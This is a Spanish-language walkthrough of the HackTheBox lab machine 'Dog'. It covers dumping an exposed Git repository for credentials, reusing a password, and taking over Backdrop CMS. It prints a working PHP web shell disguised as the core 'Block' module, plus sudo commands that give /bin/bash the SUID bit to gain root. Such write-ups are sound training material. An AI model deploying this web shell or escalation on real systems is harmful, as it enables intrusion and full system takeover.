---
title: Dog
platform: HackTheBox
difficulty: Easy
os: Linux
releaseDate: 2025-03-08
date: 2026-04-20
publishedAt: 2026-12-12
tags: [Git, RCE, Sudoers, Linux, Easy, HTB]
image: ./thumb.png
imageShape: round
userRank: 12148
rating: 3.8
---

---

# Descripcion

Dog es una máquina Linux de dificultad fácil de Hack The Box que presenta una aplicación web basada en Backdrop CMS. Durante la fase de enumeración descubriremos un repositorio Git expuesto que contiene información sensible, permitiéndonos obtener credenciales válidas para acceder al panel de administración. A partir de ahí, aprovecharemos la funcionalidad de instalación de módulos para conseguir ejecución remota de comandos (RCE) y obtener acceso inicial al sistema. Finalmente, mediante una configuración de permisos sudo sobre la herramienta Bee, conseguiremos escalar privilegios hasta obtener acceso como root.

---

# Enumeracion

## Nmap

Comenzamos realizando un escaneo de todos los puertos para identificar cuáles se encuentran abiertos.

```bash
nmap -p- --open -sS -v -n -Pn --min-rate 5000 10.129.231.223
```

![Pasted-image-20261212002751.png](./Images/Pasted-image-20261212002751.png)


Una vez identificados los puertos abiertos, realizamos un segundo escaneo para obtener información más detallada sobre los servicios y ejecutar los scripts predeterminados de Nmap.

```bash
nmap -p22,80 -sC -sV 10.129.231.223
```

![Pasted-image-20261212002756.png](./Images/Pasted-image-20261212002756.png)

Encontramos varios datos interesantes: el CMS que utiliza la página web, varios directorios especificados en el archivo `robots.txt` y la existencia de un repositorio Git expuesto en el directorio `.git`.

## Web

Utilizamos WhatWeb para identificar las tecnologías y componentes empleados por la aplicación web.

```bash
whatweb http://dog.htb
```

![Pasted-image-20261212002800.png](./Images/Pasted-image-20261212002800.png)

- Web

![Pasted-image-20261212002805.png](./Images/Pasted-image-20261212002805.png)

## Codigo fuente

Vamos a comenzar investigando el repositorio Git que hemos encontrado. Para descargar su contenido y reconstruir el repositorio en nuestra máquina, utilizaremos `git-dumper`.

```bash
git-dumper http://dog.htb/.git source
```

Una vez finalizado el proceso, obtenemos los siguientes archivos:

![Pasted-image-20261212002810.png](./Images/Pasted-image-20261212002810.png)

Vamos a revisar el archivo `settings.php` para comprobar si contiene información interesante.

![Pasted-image-20261212002814.png](./Images/Pasted-image-20261212002814.png)

![Pasted-image-20261212002818.png](./Images/Pasted-image-20261212002818.png)

```text
user: root
pass: BackDropJ2024DS2024

hash_salt: aWFvPQNGZSz1DQ701dD4lC5v1hQW34NefHvyZUzlThQ
```

Encontramos lo que parecen ser las credenciales de acceso a MySQL, además de un `hash_salt`. Las dejamos anotadas por si necesitamos utilizarlas más adelante.

Si revisamos el archivo `core/includes/bootstrap.inc`, podemos identificar la versión de Backdrop CMS que está utilizando la aplicación.

![Pasted-image-20261212002824.png](./Images/Pasted-image-20261212002824.png)

Con esta información, buscamos posibles vulnerabilidades asociadas a la versión identificada. Encontramos un RCE que permite ejecutar comandos mediante la instalación de un módulo personalizado que incluya código PHP.

Sin embargo, para aprovecharlo necesitamos autenticarnos en el CMS y disponer de un usuario con permisos suficientes para subir e instalar módulos.

Ahora vamos a buscar posibles nombres de usuario entre los archivos que hemos descargado. Para ello, probaremos a localizar las apariciones del dominio de correo `@dog.htb`.

```bash
grep -r "@dog.htb" .
```

![Pasted-image-20261212002830.png](./Images/Pasted-image-20261212002830.png)

# Shell como johncusack

## Credenciales expuestas

Encontramos dos usuarios: `tiffany` y `dog`. Vamos a probar si podemos acceder al CMS utilizando uno de estos usuarios junto con la contraseña que encontramos anteriormente.

```text
user: tiffany
pass: BackDropJ2024DS2024
```

![Pasted-image-20261212002835.png](./Images/Pasted-image-20261212002835.png)

## RCE

Una vez autenticados, vamos a crear el módulo que utilizaremos para conseguir la ejecución remota de comandos. Para ello, crearemos una carpeta llamada `shell` que contendrá dos archivos: `shell.php` y `shell.info`.

- **Creamos el archivo `shell.php`:**

```php
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
if(isset($_GET['cmd']))
{
system($_GET['cmd']);
}
?>
</pre>
</body>
</html>
```

- **Creamos el archivo `shell.info`:**

```ini
type = module
name = Block
description = Controls the visual building blocks a page is constructed
with. Blocks are boxes of content rendered into an area, or region, of a
web page.
package = Layouts
tags[] = Blocks
tags[] = Site Architecture
version = BACKDROP_VERSION
backdrop = 1.x

configure = admin/structure/block

; Added by Backdrop CMS packaging script on 2024-03-07
project = backdrop
version = 1.27.1
timestamp = 1709862662
```

- **Comprimimos la carpeta:**

```bash
tar -cvf shell.tar shell/
```

![Pasted-image-20261212002845.png](./Images/Pasted-image-20261212002845.png)

Ahora volvemos al CMS e instalamos el archivo comprimido que acabamos de crear.

![Pasted-image-20261212002850.png](./Images/Pasted-image-20261212002850.png)

![Pasted-image-20261212002854.png](./Images/Pasted-image-20261212002854.png)

Una vez instalado el módulo, podremos acceder a nuestro archivo PHP a través de la siguiente ruta:

```text
/modules/shell/shell.php?cmd=<COMMAND>
```

Debemos actuar con cierta rapidez, ya que parece que existe algún script que elimina el módulo después de instalarlo. Por tanto, si deja de estar disponible, tendremos que volver a subirlo.

![Pasted-image-20261212002900.png](./Images/Pasted-image-20261212002900.png)

Vamos a comenzar enumerando los usuarios existentes en el sistema.

![Pasted-image-20261212002905.png](./Images/Pasted-image-20261212002905.png)

## Reuso de contraseña

Encontramos dos usuarios. Vamos a comprobar si podemos acceder mediante SSH a alguno de ellos utilizando la contraseña que obtuvimos anteriormente.

```text
user: johncusack
pass: BackDropJ2024DS2024
```

```bash
ssh johncusack@<IP>
```

![Pasted-image-20261212002910.png](./Images/Pasted-image-20261212002910.png)

# Shell como root

## Enumeracion

Una vez conseguido el acceso al sistema, vamos a comprobar qué comandos podemos ejecutar con privilegios elevados mediante `sudo`.

```bash
sudo -l
```

![Pasted-image-20261212002914.png](./Images/Pasted-image-20261212002914.png)

## Bee

Encontramos un ejecutable llamado `bee`. Buscamos información sobre esta herramienta y comprobamos que está relacionada con Backdrop CMS.

Si consultamos su apartado de ayuda, podemos ver las diferentes funcionalidades que ofrece, entre ellas:

![Pasted-image-20261212002919.png](./Images/Pasted-image-20261212002919.png)

Una de las opciones disponibles permite ejecutar código PHP. Si ejecutamos esta funcionalidad mediante `sudo`, el código se ejecutará con los privilegios del usuario correspondiente.

Probamos inicialmente con el siguiente comando:

```bash
sudo /usr/local/bin/bee eval '<?php system("whoami");?>'
```

![Pasted-image-20261212002923.png](./Images/Pasted-image-20261212002923.png)

Buscando información sobre el error, encuentro que se produce porque la herramienta no consigue detectar automáticamente dónde está instalado Backdrop CMS.

En nuestro caso, la instalación se encuentra en `/var/www/html`. Podemos desplazarnos hasta ese directorio y ejecutar el comando desde allí. Otra opción es especificar directamente la ruta mediante el parámetro `--root=/var/www/html`, lo que nos permite ejecutar la herramienta desde cualquier ubicación.

Además, el comando anterior tiene otro pequeño error: al utilizar `eval`, no necesitamos incluir las etiquetas de apertura y cierre de PHP. Basta con introducir directamente el código que queremos ejecutar.

Por tanto, el comando correcto sería:

```bash
sudo /usr/local/bin/bee eval "system('id')"
```

![Pasted-image-20261212002928.png](./Images/Pasted-image-20261212002928.png)

Ahora que podemos ejecutar comandos con privilegios elevados, vamos a modificar los permisos de `/bin/bash` para añadirle el bit SUID.

```bash
sudo /usr/local/bin/bee eval "system('chmod +s /bin/bash')"
```

![Pasted-image-20261212002932.png](./Images/Pasted-image-20261212002932.png)

- **Accedemos como root:**

```bash
bash -p
```

![Pasted-image-20261212002937.png](./Images/Pasted-image-20261212002937.png)